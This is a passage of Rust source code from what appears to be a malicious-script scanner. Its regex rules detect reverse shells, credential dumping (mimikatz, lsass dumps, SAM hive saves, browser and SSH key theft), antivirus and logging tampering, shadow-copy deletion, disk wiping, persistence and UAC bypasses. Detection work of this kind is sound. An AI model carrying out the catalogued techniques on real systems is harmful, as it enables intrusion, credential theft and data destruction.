    RE_DEV_TCP_EXEC,
    r">&|0>&1|/bin/(?:ba)?sh|bash\s+-i|\bsh\s+-i\b|\bnc\b|ncat|socat"
);
re_static!(
    RE_NETCAT_EXEC,
    r#"\b(?:nc|ncat|netcat)\b[^\n]{0,120}\s(?:-e|--exec)\s+(?:/bin/)?(?:ba?sh|cmd(?:\.exe)?)\b"#
);
re_static!(
    RE_SOCAT_EXEC,
    r#"\bsocat\b[^\n]{0,200}\bexec:(?:/bin/)?(?:ba?sh|cmd(?:\.exe)?)\b"#
);
re_static!(
    RE_PY_SOCKET_CONNECT,
    r#"\.connect\s*\(\s*\(\s*['"][^'"]+['"]\s*,\s*\d+"#
);
re_static!(RE_SHELL_EXEC_MARKERS, r"dup2|subprocess|/bin/(?:ba)?sh|cmd\.exe|os\.system");
re_static!(RE_KEYLOOP, r"\b(?:while|for)\s*\(|\btimer\b|wscript\.sleep|start-sleep");
re_static!(RE_KEYBOARD_HOOK, r"wh_keyboard|keyboard|0x1\b|\b13\b");
re_static!(RE_HOOK_LOOP, r"getmessage|peekmessage|while|timer|callnexthookex");
re_static!(RE_BITMAP, r"bitmap|system\.drawing");
re_static!(RE_SCREEN_SAVE, r"\.save\s*\(|memorystream|tobase64|upload|\.write\s*\(");
re_static!(RE_BITBLT, r"bitblt|printwindow");
re_static!(RE_BITMAP_SAVE, r"bitmap|save|getdibits");
re_static!(RE_SC_CREATE, r"\bsc(?:\.exe)?\s+create\b|new-service\b");
re_static!(RE_BINPATH, r"binpath|binarypathname");
re_static!(
    RE_SERVICE_SUSPICIOUS,
    r#"%temp%|%appdata%|users\\public|programdata|https?://|powershell|wscript|cmd\.exe|\.vbs\b|\.js\b|\.bat\b|\$env:(?:temp|tmp|appdata|localappdata|programdata|userprofile|public)"#
);
re_static!(
    RE_SHADOW_DELETE,
    r"vssadmin(?:\.exe)?\s+delete\s+shadows|wmic(?:\.exe)?\s+shadowcopy\s+delete|win32_shadowcopy"
);
re_static!(
    RE_BCDEDIT_SABOTAGE,
    r"\bbcdedit(?:\.exe)?\b[^\n]{0,200}(?:recoveryenabled\s+no|bootstatuspolicy\s+ignoreallfailures)\b"
);
re_static!(
    RE_DISKPART_CLEAN,
    r"\bselect\s+(?:disk|volume)\b[\s\S]{0,200}\bclean\b|\bclean\b[\s\S]{0,160}\bselect\s+(?:disk|volume)\b"
);
re_static!(
    RE_DISK_FORMAT,
    r"\bformat(?:\.com)?\s+[a-z]:|cipher(?:\.exe)?\s+/w|wbadmin(?:\.exe)?\s+delete\s+(?:catalog|series|systemstate)"
);
re_static!(RE_DELETE_CMD, r"\b(?:deletefolder|remove-item|rmdir|rd|del|erase)\b");
re_static!(RE_SEGMENT_SPLIT, r"[;&|\r\n]");
re_static!(RE_RECURSIVE_SWITCH, r"/[a-z]*s[a-z]*\b");
// 注意：Rust regex 不支持 lookahead，这里把原 Python 的前瞻边界改成消费边界；
// 判定仍是「整段删除目标后必须紧跟路径分隔/空白/引号/结尾」。
re_static!(
    RE_SYSTEM_DELETE_TARGET,
    r#"[a-z]:\\+windows\\+(?:system32|syswow64|drivers)(?:[\\\s"';&|),]|$)|(?:%systemroot%|%windir%|\$env:(?:systemroot|windir))\\+(?:system32|syswow64|drivers)(?:[\\\s"';&|),]|$)|[a-z]:\\+(?:windows|users)(?:\\\*?)?(?:[\s"';&|),]|$)|(?:%systemroot%|%windir%|\$env:(?:systemroot|windir))(?:\\\*?)?(?:[\s"';&|),]|$)"#
);
re_static!(
    RE_WIPE_DELETE_TARGET,
    r#"[a-z]:\\+(?:\*)?(?:[\s"';&|),]|$)|[a-z]:\\+(?:program files(?: \(x86\))?|programdata|users)(?:\\\*?)?(?:[\s"';&|),]|$)|(?:%systemdrive%|\$env:systemdrive)(?:\\\*?)?(?:[\s"';&|),]|$)|(?:%userprofile%|%programfiles%|%programdata%|\$env:(?:userprofile|programfiles|programdata)|%home%|\$home)(?:\\\*?)?(?:[\s"';&|),]|$)"#
);
re_static!(
    RE_ACCOUNT_ADD,
    r#"\bnet(?:1)?(?:\.exe)?\s+user\s+[^\s"']+\s+(?:[^\n]*\s)?/add\b|new-localuser\b"#
);
re_static!(
    RE_ACCOUNT_PASSWORD,
    r#"\bnet(?:1)?(?:\.exe)?\s+user\s+[^\s"']+\s+[^\s"'/][^\s"']*"#
);
re_static!(RE_ACCOUNT_PASSWORD_FLAG, r#"\bnet(?:1)?(?:\.exe)?\s+user\s+[^\s"']+\s+/"#);
re_static!(
    RE_LOCALGROUP_ADMIN,
    r#"\bnet(?:1)?(?:\.exe)?\s+localgroup\s+(?:administrators?|administradores)\s+[^\n]*?/add\b|\badd-localgroupmember\b[^\n]{0,160}(?:administrators?|administradores|-sid\s+["']?s-1-5-32-544\b)"#
);
re_static!(RE_AV_STOP, r#"\breg(?:\.exe)?\s+delete\b|regdelete\b"#);
re_static!(RE_AV_RUN_KEY, r"currentversion\\+run(?:once)?\b");
re_static!(
    RE_AV_PRODUCT,
    r"avp|norton|navw|kaspersky|mcafee|panda|trend|nod32|eset|symantec|zonealarm|truevector|security"
);
re_static!(
    RE_NETSH_FIREWALL,
    r"\bnetsh\s+(?:advfirewall\s+set\s+[^\n]{0,80}\bstate\s+off\b|(?:advfirewall\s+)?firewall\s+set\s+[^\n]{0,120}\b(?:off|disable)\b)"
);
re_static!(RE_NETFW_FALSE, r#"-enabled[\s:]+["']?\$?false\b"#);
re_static!(
    RE_POLICY_SABOTAGE,
    r"disabletaskmgr|disableregistrytools|disablecmd|nofolderoptions|hidefileext|norun\b|nodriveautorun"
);
re_static!(
    RE_POLICY_WRITE,
    r"reg(?:\.exe)?\s+add|reg\.?write\b|(?:set|new)-itemproperty"
);
re_static!(RE_WEVTUTIL_CLEAR, r"wevtutil(?:\.exe)?\s+cl\b|clear-eventlog\b");
re_static!(
    RE_EVENTLOG_DISABLE,
    r#"\b(?:net|sc(?:\.exe)?)\s+(?:stop|delete)\s+["']?eventlog\b|\bsc(?:\.exe)?\s+config\s+["']?eventlog\b[^\n]{0,80}\bstart=\s*disabled\b|\bstop-service\b[^\n]{0,120}\beventlog\b|\bset-service\b[^\n]{0,120}\beventlog\b[^\n]{0,120}-startuptype\s+disabled\b|\bset-service\b[^\n]{0,120}-startuptype\s+disabled\b[^\n]{0,120}\beventlog\b|\bwevtutil(?:\.exe)?\s+sl\b[^\n]{0,160}\b(?:eventlog|application|system|security|setup|forwardedevents)\b[^\n]{0,100}/(?:e|enabled):false\b"#
);
re_static!(
    RE_TASKKILL_CRITICAL,
    r#"taskkill[^\n]{0,80}/im\s+["']?(services|winlogon|svchost|csrss|lsass|smss|wininit)\.exe"#
);
re_static!(
    RE_TASKKILL_CRITICAL_CORE,
    r#"taskkill[^\n]{0,80}/im\s+["']?(winlogon|lsass|csrss|smss|wininit)\.exe"#
);
re_static!(RE_ATTR_HIDDEN, r"attrib\s+\+h\b|attributes\s*=.*\bor\s+2\b|setfileattr");
re_static!(
    RE_OUTLOOK_RECIPIENTS,
    r"mapi|addresslists|addressentries"
);
re_static!(RE_OUTLOOK_SEND, r"\.send\b|createitem");
re_static!(
    RE_SELF_REF,
    r"wscript\.scriptfullname|wscript\.scriptname|%0\b|\$myinvocation\.mycommand|scriptname\b"
);
re_static!(
    RE_COPY_SELF,
    r"\.copy\s|filecopy|copyfile|readall|opentextfile\s*\(\s*wscript|getfile\s*\(\s*wscript"
);
re_static!(
    RE_INFECT,
    r"opentextfile[\s\S]{0,220}(?:,\s*2\b|forwriting|write)|createfile|\.write\b|writeline"
);
re_static!(
    RE_WORM_EXT_FILTER,
    r"\.vbs\b|\.vbe\b|\.js\b|\.jse\b|\.hta\b|\.jpg\b|\.jpeg\b|\.mp3\b|\.doc\b"
);
re_static!(
    RE_COPY_SELF_EVIDENCE,
    r"(?:\.copy\s*[^\n]{0,120}(?:scriptfullname|%0\b)|(?:filecopy|copyfile)\s+[^\n]{0,160}(?:scriptfullname|%0\b)|open(?:text)?file\s*\(\s*(?:wscript\.)?scriptfullname|getfile\s*\(\s*(?:wscript\.)?scriptfullname)"
);
re_static!(
    RE_SCRIPT_EXT_WRITE,
    r"(?:createfile|createtextfile|open(?:text)?file|\.write\b|savetofile)[\s\S]{0,220}\.(?:vbs|vbe|js|jse|bat|cmd|exe|hta|scr)\b"
);
re_static!(
    RE_DRIVE_ENUM,
    r"for\s+each\s+\w+\s+in\s+[^\r\n]{0,120}\.drives|for\s*\(\s*[^\r\n)]{0,80}\.drives|\bdrivetype\b|get-psdrive"
);
re_static!(
    RE_DRIVE_WRITE,
    r"copyfile\b|\.copy\s|createtextfile\b|open(?:text)?file[^\r\n]{0,140}(?:forwriting|,\s*2\b)|copy-item\b|set-content\b|out-file\b|writeall|\bwrite\s*\("
);
re_static!(
    RE_DRIVE_SPREAD_TARGET,
    r#"scriptfullname|scriptname|%0\b|\$myinvocation|pscommandpath|autorun\.inf|driveletter\s*&\s*["']\\|\.rootfolder|[a-z]\s*:\s*\\+[^\r\n]{0,80}\.(?:vbs|vbe|js|jse|bat|cmd|exe|scr)\b"#
);
re_static!(
    RE_WORM_FILE_WRITE,
    r"open(?:text)?file[\s\S]{0,260}(?:,\s*2\b|forwriting)[\s\S]{0,260}(?:write|savetofile)"
);
re_static!(RE_MIRC_DCC, r"dcc\s+send|/dcc");
re_static!(RE_AUTORUN_MARKER, r"\[autorun\]|shellexecute");
re_static!(
    RE_ASSOC_PROGID,
    r"(?:classes\\+|hkcr:(?:[\\/]+)?|hkcr\\+|registry::hkey_classes_root\\+)(?:txtfile|hlpfile|regfile|chmfile|chm\.file|exefile|batfile|inifile|cmdfile|vbsfile|jsfile|jsefile|wsffile)"
);
re_static!(RE_ASSOC_COMMAND, r"shell\\+open\\+command");
re_static!(
    RE_ASSOC_SUSPICIOUS_VALUE,
    r#"powershell|pwsh|mshta|rundll32|regsvr32|cmd(?:\.exe)?\b|https?://|%temp%|%tmp%|%appdata%|appdata|users\\|programdata|\\\\[^\s"']*\.(?:exe|vbs|vbe|js|jse|wsf|hta|ps1|bat|cmd|scr)\b"#
);
re_static!(
    RE_BAT_ECHO_WRITE,
    r#"\becho\b[^\r\n]{0,220}>>?\s*["']?[^\s"']+\.(?:bat|vbs|js|ps1|reg|hta)\b"#
);
re_static!(
    RE_BAT_ECHO_MALICIOUS,
    r#"\btasklist\b|\bsc\s+(?:start|create|delete)\b|\breg(?:\.exe)?\s+add\b|\bnet\s+(?:stop|user|localgroup)\b|\bvssadmin\b|\bbcdedit\b|\bcertutil\b|\bbitsadmin\b|\bpowershell\b|\bmshta\b|\bstart\s+[\w"]|\bdel\s+/|\brd\s+/s|\brundll32\b|\bregsvr32\b|wscript\.exe|cscript\.exe"#
);
re_static!(RE_BROWSER_POPUP, r"window\.open\s*\(|(?:^|[^.\w])openwindow\s*\(");
re_static!(
    RE_BROWSER_LOOP,
    r"(?:for|while)\s*\([^)\r\n]{0,200}\)\s*\{?[^}]{0,400}(?:window\.open\s*\(|(?:^|[^.\w])openwindow\s*\()"
);
re_static!(
    RE_BROWSER_UNLOAD_POPUP,
    r#"(?:onunload|onbeforeunload|addeventlistener\s*\(\s*['"](?:unload|beforeunload)['"])[^\r\n]{0,400}(?:window\.open\s*\(|(?:^|[^.\w])openwindow\s*\()"#
);
re_static!(
    RE_BROWSER_KEYBOARD,
    r#"(?:keycode|which|key)\s*=+\s*["']?(?:18|115|17|46)["']?[^\r\n]{0,160}(?:return\s+false|preventdefault\s*\(|keycode\s*=\s*0\b)|(?:return\s+false|preventdefault\s*\()[^\r\n]{0,160}(?:keycode|which|key)\s*=+\s*["']?(?:18|115|17|46)["']?"#
);
re_static!(
    RE_BROWSER_FAVORITE,
    r"window\.external\s*\.\s*addfavorite\b|\bexternal\s*\.\s*addfavorite\s*\("
);
re_static!(
    RE_FODHELPER,
    r"\b(?:fodhelper|computerdefaults|sdclt|eventvwr)(?:\.exe)?\b"
);
re_static!(
    RE_UAC_REG,
    r"hkc?u\\+software\\+classes|hkcr:[\\/]"
);
re_static!(
    RE_UAC_TARGET,
    r"ms-settings|mscfile|\\+shell\\+open\\+command|delegateexecute"
);
re_static!(RE_VM_QUERY, r"win32_computersystem|manufacturer|model");
re_static!(
    RE_OFFICE_STARTUP_PATH,
    r"\bxlstart\b|microsoft[\\/]+word[\\/]+startup\b|microsoft[\\/]+outlook[\\/]+vba"
);
re_static!(RE_INSTALLUTIL, r"\binstallutil(?:\.exe)?\b");
re_static!(
    RE_INSTALLUTIL_CONSOLE_OFF,
    r"[/-]logtoconsole=false\b"
);
re_static!(RE_INSTALLUTIL_SWITCH_U, r"(?:^|\s)[/-]u(?:\s|$)");
re_static!(RE_ANTI_DEBUG, r"isdebuggerpresent|checkremotedebuggerpresent");
re_static!(RE_RUNAS, r"runas\b|verb\s+runas|shell\.execute");
re_static!(RE_RUNAS_TARGET, r"scriptfullname|%0\b|\.exe\b|\.vbs\b");
re_static!(
    RE_VBS_SHELL,
    r#"(?:createobject|getobject)\s*\(\s*["']?(?:wscript\.shell|shell\.application)|\bwscript\.shell\b|\bshell\.application\b"#
);
re_static!(RE_VBS_RUN, r"\.(?:run|exec)\b");
re_static!(RE_VBS_IE_DOC_ACTION, r"\.document\.(?:documentelement|body|write)");
re_static!(RE_VBS_NAVIGATE, r"\.navigate\b");
re_static!(
    RE_VBS_IE_SUSPICIOUS,
    r"https?://|\\\\|javascript:|vbscript:|executescript|\bvisible\s*=\s*(?:0|false|\$false)\b|\.silent\s*=\s*(?:true|-1|\$true)\b"
);
re_static!(
    RE_VBS_RUN_STRONG,
    r"https?://|\\\\|powershell|pwsh|wscript|cscript|mshta|regsvr32|rundll32|(?:%temp%|%tmp%|appdata|users\\public|\\temp\\)[^\r\n>]*\.(?:exe|vbs|vbe|js|jse|wsf|hta|ps1|bat|cmd|scr)\b|\s-(?:enc|encodedcommand)\b|frombase64|base64|vssadmin|bcdedit|schtasks|wmic|taskkill|certutil|bitsadmin|net(?:1)?(?:\.exe)?\s+(?:user|stop|share|localgroup)|sc(?:\.exe)?\s+(?:create|delete|stop|config)|del\s+/[a-z]|format\s+[a-z]:"
);
re_static!(
    RE_VBS_RUN_ARG,
    r"\.(?:run|exec)\s*\(?\s*([a-z_][a-z0-9_.]*)"
);
re_static!(RE_VBS_SHELL_EXECUTE, r"\.shellexecute\b");
re_static!(
    RE_VBS_SHELL_PAYLOAD,
    r"https?://|\\\\|powershell|pwsh|wscript|cscript|mshta|regsvr32|rundll32|cmd(?:\.exe)?\b|(?:%temp%|%tmp%|appdata|users\\public|\\temp\\)[^\r\n>]*\.(?:exe|vbs|vbe|js|jse|wsf|hta|ps1|bat|cmd|scr)\b|\s-(?:enc|encodedcommand)\b|frombase64|base64|chr\s*\(|vssadmin|bcdedit|schtasks|wmic|taskkill|certutil|bitsadmin|net(?:1)?(?:\.exe)?\s+(?:user|stop|share|localgroup)|sc(?:\.exe)?\s+(?:create|delete|stop|config)|del\s+/[a-z]|format\s+[a-z]:"
);
re_static!(RE_SHELL_DOWNLOAD_TOOL, r"\b(?:wget|curl)\b");
re_static!(
    RE_SHELL_REMOTE_EXEC,
    r#"chmod\s+[+0-7]*[xX]|chmod\s+777|\|\s*(?:(?:ba|da|a|z)?sh|python\d*|perl|ruby|node|php)\b|\b(?:sh|bash|dash|ash|zsh|python\d*|perl|ruby|node|php)\s+/(?:tmp|var/tmp|dev/shm)/\S+|(?:&&|;)\s*/(?:tmp|var/tmp|dev/shm)/\S+|(?:&&|;)\s*(?:ba|da|a|z)?sh\s+[^\s;&|]+|(?:&&|;)\s*\./\S+"#
);
re_static!(
    RE_MASSCAN_CMD,
    r"masscan\b[^\n]*(?:--range|--ports|--max-rate)|\./masscan\b"
);
re_static!(
    RE_MASSCAN_BRUTE,
    r"\b(?:brute(?:-?force)?|banner|hydra|medusa|patator|sshpass|found\.ssh)\b"
);
re_static!(RE_MASSCAN_PROTO, r"\b(?:ssh|22|banner|brute|found\.ssh)\b");
re_static!(RE_CONCAT_QUOTE, r#"["'][^"'\n]{1,80}["']\s*(?:\+|&)\s*["']"#);
re_static!(
    RE_DYNAMIC_EXEC,
    r"\b(?:eval\s*\(|execute\s*\(|executeglobal\s*\(|\biex\b|invoke-expression)|\[\s*scriptblock\s*\]\s*::\s*create\s*\("
);
re_static!(RE_JS_0X, r"_0x[0-9a-fA-F]{4,}");
re_static!(RE_CREATEOBJECT_REPLACE, r"createobject\s*\(\s*replace\s*\(");
re_static!(RE_HEX_BLOB, r"[0-9a-fA-F]{2000,}");
re_static!(RE_CARET_ESCAPE, r"\^[a-z]");
re_static!(RE_HEX_ESCAPE, r"\\x[0-9a-f]{2}");
re_static!(
    RE_EVAL_DECODE,
    r"\b(?:eval|execute|executeglobal|settimeout|setinterval|(?:new\s+)?function)\s*\(\s*(?:window\.)?(?:atob|unescape|decodeuricomponent)\s*\("
);
re_static!(
    RE_DEFENDER_FEATURE,
    r"disable(?:antispyware|antivirus|realtimemonitoring|behaviormonitoring|ioavprotection|scriptscanning|archivescanning|emailscanning|removabledrivescanning|blockatfirstseen)"
);
re_static!(RE_DEFENDER_ZERO_FEATURE, r"(?:spynetreporting|mapsreporting|tamperprotection)\b");
re_static!(RE_DEFENDER_CONSENT, r"submitsamplesconsent\b");
re_static!(RE_DEFENDER_EXCLUSION, r"windows defender\\+exclusions\b");
re_static!(RE_ENABLE_FIREWALL, r"enablefirewall\b");
re_static!(
    RE_DEFENDER_REG_WRITE,
    r"\breg(?:\.exe)?\s+add\b|reg\.?write\b|(?:set|new)-itemproperty\b"
);
re_static!(
    RE_VALUE_ON,
    r#"(?:/d\s+["']?(?:1|0x0*1)\b|-value\s+["']?\$?(?:true|1)\b|(?:=|,)\s*["']?(?:1|true|\$true)\b|dword:0*1\b)"#
);
re_static!(
    RE_VALUE_ZERO,
    r#"(?:/d\s+["']?(?:0|0x0+|disabled)\b|-value\s+["']?\$?(?:false|0|disabled)\b|(?:=|,)\s*["']?(?:0|false|\$false|disabled)\b|dword:0+\b)"#
);
re_static!(
    RE_VALUE_CONSENT,
    r#"(?:/d\s+["']?2\b|-value\s+["']?2\b|(?:=|,)\s*["']?2\b|dword:0*2\b)"#
);
re_static!(
    RE_CRED_COMSVCS,
    r"\bcomsvcs(?:\.dll)?\b[^\n]{0,80}\bminidump\b"
);
re_static!(
    RE_CRED_PROCDUMP,
    r"\bprocdump(?:64)?(?:\.exe)?\b[^\n]{0,120}\blsass(?:\.exe)?\b"
);
re_static!(
    RE_CRED_REG_SAVE,
    r"\breg(?:\.exe)?\s+save\s+(?:hklm\\+)?(?:sam|system|security)\b"
);
re_static!(
    RE_CRED_NTDSUTIL,
    r"\bntdsutil(?:\.exe)?\b[\s\S]{0,160}\b(?:ac\s+i\s+ntds|ifm)\b"
);
re_static!(
    RE_CRED_MIMIKATZ,
    r"\b(?:mimikatz|sekurlsa|invoke-mimikatz)\b"
);
re_static!(
    RE_CRED_ESENTUTL,
    r"\besentutl(?:\.exe)?\b[^\n]{0,160}\bntds\.dit\b"
);
re_static!(
    RE_CRED_BROWSER_FILE,
    r"login data\b|web data\b|logins\.json\b|key4\.db\b|cookies\.sqlite\b|(?:google\\+chrome|microsoft\\+edge|bravesoftware|opera software|mozilla\\+firefox|user data|profiles)[^\n]{0,80}\bcookies\b"
);
re_static!(
    RE_CRED_BROWSER_ACTION,
    r"\b(?:copy|xcopy|copy-item|copyfile|compress-archive|makecab|7za?|rar)(?:\.exe)?\b|\.copy\b|file\s*\]?\s*::\s*copy\b"
);
re_static!(
    RE_CRED_BROWSER_DEST,
    r"%temp%|%tmp%|users[\\/]+public|programdata|/tmp/|[\\/]temp[\\/]|\$env:(?:temp|tmp|public|programdata)|uploadfile|-infile\b|invoke-webrequest|invoke-restmethod|webclient|https?://|\.zip\b|\.rar\b|\.7z\b"
);
re_static!(
    RE_CRED_WIFI_DUMP,
    r"\bnetsh(?:\.exe)?\s+wlan\s+show\s+profiles?\b[^\n]{0,200}\bkey\s*=\s*clear\b"
);
re_static!(RE_CRED_MINIDUMP_WRITE, r"\bminidumpwritedump\b");
re_static!(RE_CRED_SSH_PATH, r"\.ssh\b");
re_static!(RE_CRED_SSH_KEY, r"id_(?:rsa|ed25519|ecdsa|dsa)\b");
re_static!(
    RE_STOP_CRITICAL,
    r#"\bstop-process\b[^\n]{0,100}(?:-name\s+)?["']?(winlogon|lsass|csrss|smss|wininit)\b"#
);
re_static!(
    RE_PS_CHAR_CAST,
    r"(?i)\[\s*char\s*\]\s*(0x[0-9a-f]{1,4}|\d{1,5})\b"
);
re_static!(
    RE_WMI_PERSIST_ACTION,
    r"\bspawninstance_?|\bput_|set-wmiinstance|set-ciminstance|new-ciminstance|register-cimindicationevent|invoke-cimmethod|\bmofcomp(?:\.exe)?\b|\bwmic(?:\.exe)?\b[^\n]{0,200}\bcreate\b"
);
re_static!(RE_WINLOGON_PATH, r"currentversion[\\/]+winlogon\b");
re_static!(
    RE_WINLOGON_VALUE,
    r#"/v\s+["']?(?:shell|userinit|taskman|notify)\b|-name\s+["']?(?:shell|userinit|taskman|notify)\b|["'](?:shell|userinit|taskman|notify)["']\s*[,=]|\b(?:shell|userinit|taskman)\s*="#
);
re_static!(RE_APPINIT, r"\bappinit_dlls\b");
re_static!(RE_IFEO_PATH, r"image file execution options\b");
re_static!(
    RE_IFEO_DEBUGGER,
    r#"/v\s+["']?debugger\b|-name\s+["']?debugger\b|["']debugger["']\s*[,=]|\bdebugger\s*="#
);
re_static!(RE_EXPLORER_RUN, r"(?:policies[\\/]+)?explorer[\\/]+run\b");
re_static!(RE_COM_CLSID, r"classes[\\/]+(?:wow6432node[\\/]+)?clsid[\\/]+");
re_static!(RE_COM_SERVER_KEY, r"(?:inprocserver32|localserver32)\b");
re_static!(
    RE_COM_WRITE,
    r"\breg(?:\.exe)?\s+add\b|reg\.?write\b|(?:set|new)-itemproperty\b|\bset-item\b|\.setvalue\s*\("
);
re_static!(
    RE_COM_SUSPICIOUS_TARGET,
    r#"%temp%|%tmp%|users[\\/]+public|/tmp/|[\\/]temp[\\/]|appdata[\\/]+local[\\/]+temp|downloads[\\/]+|scrobj\.dll|\.sct\b|jscript\.dll|vbscript\.dll|powershell(?:\.exe)?|wscript(?:\.exe)?|cscript(?:\.exe)?|mshta(?:\.exe)?|cmd(?:\.exe)?\b"#
);
re_static!(RE_DESKTOP_PATH, r"control panel\\+desktop\b");
re_static!(RE_SCRNSAVE, r"\bscrnsave\.exe\b");
re_static!(RE_REG_SETVALUE, r"\.setvalue\s*\(");
re_static!(RE_RDP_DENY, r"\bfdenytsconnections\b");
re_static!(
    RE_RDP_FIREWALL_OPEN,
    r#"\bnetsh\b[^\n]{0,160}\b(?:advfirewall\s+firewall\s+)?(?:add|set)\s+rule\b[^\n]{0,220}(?:3389|remote desktop)|netsh\b[^\n]{0,180}\bfirewall\b[^\n]{0,120}\b(?:add|set)\b[^\n]{0,160}3389|(?:enable|new)-netfirewallrule\b[^\n]{0,180}(?:remote desktop|3389)"#
);
re_static!(
    RE_LANGUAGE_MODE_FULL,
    r#"languagemode\s*=\s*["']?full(?:language)?\b|languagemode\s*\]?\s*::\s*full(?:language)?\b"#
);
re_static!(
    RE_ACCESSIBILITY_TARGET,
    r"\b(?:sethc|osk|utilman|magnify|narrator|displayswitch)\.exe\b"
);
re_static!(
    RE_ACCESSIBILITY_SOURCE,
    r"\b(?:cmd|powershell|pwsh|explorer)(?:\.exe)?\b"
);
re_static!(
    RE_ACCESSIBILITY_COPY_ACTION,
    r#"(?:\b(?:copy|xcopy|copy-item|copyfile)\b|\.copy\b|file\s*\]?\s*::\s*copy\b)"#
);
re_static!(
    RE_UAC_VALUE,
    r"\b(?:enablelua|consentpromptbehavioradmin|promptonsecuredesktop)\b"
);
re_static!(RE_UAC_PATH, r"policies[\\/]+system\b");
re_static!(RE_LSA_PPL_VALUE, r"\brunasppl(?:boot)?\b");
re_static!(RE_LSA_PATH, r"control[\\/]+lsa\b");
re_static!(
    RE_PS_LOG_PATH,
    r"powershell[\\/]+(?:scriptblocklogging|modulelogging|transcription)\b"
);
re_static!(
    RE_PS_LOG_VALUE,
    r"\benable(?:scriptblock(?:invocation)?logging|modulelogging|transcripting|transcription|logging)\b"
);
re_static!(
    RE_MPCMD_DEF_REMOVE,
    r"\bmpcmdrun(?:\.exe)?\b[^\n]{0,140}-removedefinitions\b"
);
re_static!(RE_GPP_CPASSWORD, r"\bcpassword\b");
re_static!(
    RE_GPP_TARGET,
    r"sysvol|groups\.xml|get-gpppassword|gpppassword|gpp\.py"
);
re_static!(
    RE_WMIC_XSL,
    r#"\bwmic(?:\.exe)?\b[^\n]{0,220}/format:(?:["']?https?://[^\n"']*|["'][^"\r\n]+\.xsl\b|[^\s"']+\.xsl\b)"#
);

const AV_SERVICES: &str = "windefend|windows defender|sense|securityhealthservice|wdnissvc|wuauserv|sharedaccess|mpssvc|mcafee|mcshield|avast|avastsvc|avgsvc|avp|kaspersky|ekrn|eset|nod32|symantec|ccsvchst|avguard|360rp|360sd|360safe|360tray|zhudongfangyu|qqpcmgr";
const AV_PROCESSES: &str = "msmpeng|msascui|avp|ekrn|ccsvchst|avguard|360tray|qqpcmgr|zhudongfangyu|avastsvc|avgsvc|mcshield";

static RE_AV_DISABLE: LazyLock<Regex> = LazyLock::new(|| {
    let pattern = format!(
        r#"\b(?:net|sc(?:\.exe)?)\s+(?:stop|delete)\s+["']?(?:{AV_SERVICES})\b|\bsc(?:\.exe)?\s+config\s+["']?(?:{AV_SERVICES})\b[^\n]{{0,80}}\bstart=\s*disabled\b|\bstop-service\b[^\n]{{0,120}}\b(?:{AV_SERVICES})\b|\bset-service\b[^\n]{{0,120}}\b(?:{AV_SERVICES})\b[^\n]{{0,120}}-startuptype\s+disabled\b|\bset-service\b[^\n]{{0,120}}-startuptype\s+disabled\b[^\n]{{0,120}}\b(?:{AV_SERVICES})\b|\bstop-process\b[^\n]{{0,100}}\b(?:{AV_PROCESSES})\b"#
    );
    Regex::new(&pattern).expect("AV disable regex")
});
static RE_AV_TASKKILL: LazyLock<Regex> = LazyLock::new(|| {
    let pattern = format!(r"\b(?:{AV_PROCESSES})\.exe\b");
    Regex::new(&pattern).expect("AV taskkill regex")
});

// ---------------------------------------------------------------------------
// 规则收集器
// ---------------------------------------------------------------------------

fn scheduled_payload_suspicious(window: &str) -> bool {
    if RE_SCHEDULED_TEMP.is_match(window) || RE_HAS_HTA.is_match(window) {
        return true;
    }
    if !RE_SCHEDULED_TARGET.is_match(window) {
        return false;
    }
    if RE_SCHEDULED_RISK.is_match(window) || RE_ENCODED_SWITCH.is_match(window) {
        return true;
    }
    RE_SCHEDULED_REMOTE_TOOL.is_match(window) && window.contains("http")
}

fn collect_watchdog(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    if low.contains("goto") && low.contains(':') {
        let labels: Vec<&str> = RE_WATCHDOG_LABEL
            .captures_iter(low)
            .filter_map(|caps| caps.get(1).map(|m| m.as_str()))
            .collect();
        if !labels.is_empty() && low.contains("goto") {
            let targets: Vec<&str> = RE_WATCHDOG_GOTO
                .captures_iter(low)
                .filter_map(|caps| caps.get(1).map(|m| m.as_str()))
                .collect();
            let has_loop = targets.iter().any(|target| labels.contains(target));
            if has_loop && RE_WATCHDOG_WAIT.is_match(low) {
                hits.push(hit("watchdog_loop"));
            }
        }
    }
    if low.contains("tasklist")
        && (low.contains("findstr") || low.contains("find "))
        && RE_WATCHDOG_POLL_FLAG.is_match(low)
    {
        hits.push(hit("watchdog_process_poll"));
    }
    let watchdog_context = hits
        .iter()
        .any(|item| item.id == "watchdog_loop" || item.id == "watchdog_process_poll");
    if watchdog_context
        && contains_any(
            low,
            &["sc start", "sc create", "sc config", "sc.exe", "net start"],
        )
        && (RE_SC_START.is_match(low) || RE_NET_START.is_match(low))
    {
        hits.push(hit("watchdog_service_restart"));
    }
    hits
}

fn collect_scheduled_tasks(ctx: &Ctx<'_>) -> Vec<Hit> {
    let mut hits = Vec::new();
    let low: &str = ctx.compact.as_ref();
    if low.contains("schtasks") {
        if RE_SCHTASKS_CREATE.is_match(low) {
            hits.push(hit("schtasks_create"));
        }
        if RE_SCHTASKS_SYSTEM.is_match(low) {
            hits.push(hit("schtasks_system"));
        }
        for m in RE_SCHTASKS_TR.find_iter(low) {
            let tail_raw = window_after(low, m.end(), 360);
            let tail = first_line(&tail_raw).to_string();
            let tail = RE_SCHTASKS_TR_SPLIT
                .split(&tail)
                .next()
                .unwrap_or("")
                .to_string();
            if scheduled_payload_suspicious(&tail) {
                hits.push(hit("schtasks_payload"));
                break;
            }
        }
    }
    if low.contains("register-scheduledtask") {
        if RE_REGISTER_TASK.is_match(low) {
            hits.push(hit("schtasks_create"));
        }
        if RE_TASK_USER.is_match(low) {
            hits.push(hit("schtasks_system"));
        }
    }
    if low.contains("new-scheduledtaskaction") || low.contains("register-scheduledtask") {
        for m in RE_TASK_ACTION.find_iter(low) {
            let tail_raw = window_after(low, m.start(), 400);
            let tail = first_line(&tail_raw);
            if scheduled_payload_suspicious(tail) {
                hits.push(hit("schtasks_payload"));
                break;
            }
        }
    }
    hits
}

fn mppreference_disables(window: &str) -> bool {
    if RE_MP_EXCLUSION.is_match(window) || RE_MP_STRONG.is_match(window) {
        return true;
    }
    for m in RE_MP_DISABLE.find_iter(window) {
        let tail = window_after(window, m.end(), 24);
        if !RE_MP_FALSE_TAIL.is_match(tail) {
            return true;
        }
    }
    false
}

fn defender_registry_tamper(low: &str) -> bool {
    if !low.contains("windows defender") || !RE_DEFENDER_REG_WRITE.is_match(low) {
        return false;
    }
    for m in RE_DEFENDER_EXCLUSION.find_iter(low) {
